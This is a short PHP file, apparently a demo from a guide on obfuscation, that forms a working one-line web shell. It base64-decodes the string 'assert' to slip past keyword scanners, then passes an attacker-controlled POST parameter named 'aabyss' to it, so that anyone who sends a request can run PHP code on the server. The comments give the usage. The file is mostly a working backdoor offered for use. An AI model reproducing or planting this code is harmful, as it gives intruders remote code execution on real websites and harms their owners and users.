<?php
// Demo for Guide 1.1 Base64 Encoding | 手册 1.1 Base64编码
// base64_decode("YXNzZXJ0") 解密后为 assert 高危函数
// 用法 Usage: POST aabyss=<php_code>
$f = base64_decode("YXNzZXJ0");      // assert（高危函数）
$f($_POST[aabyss]);                  // assert($_POST[aabyss]);
?>
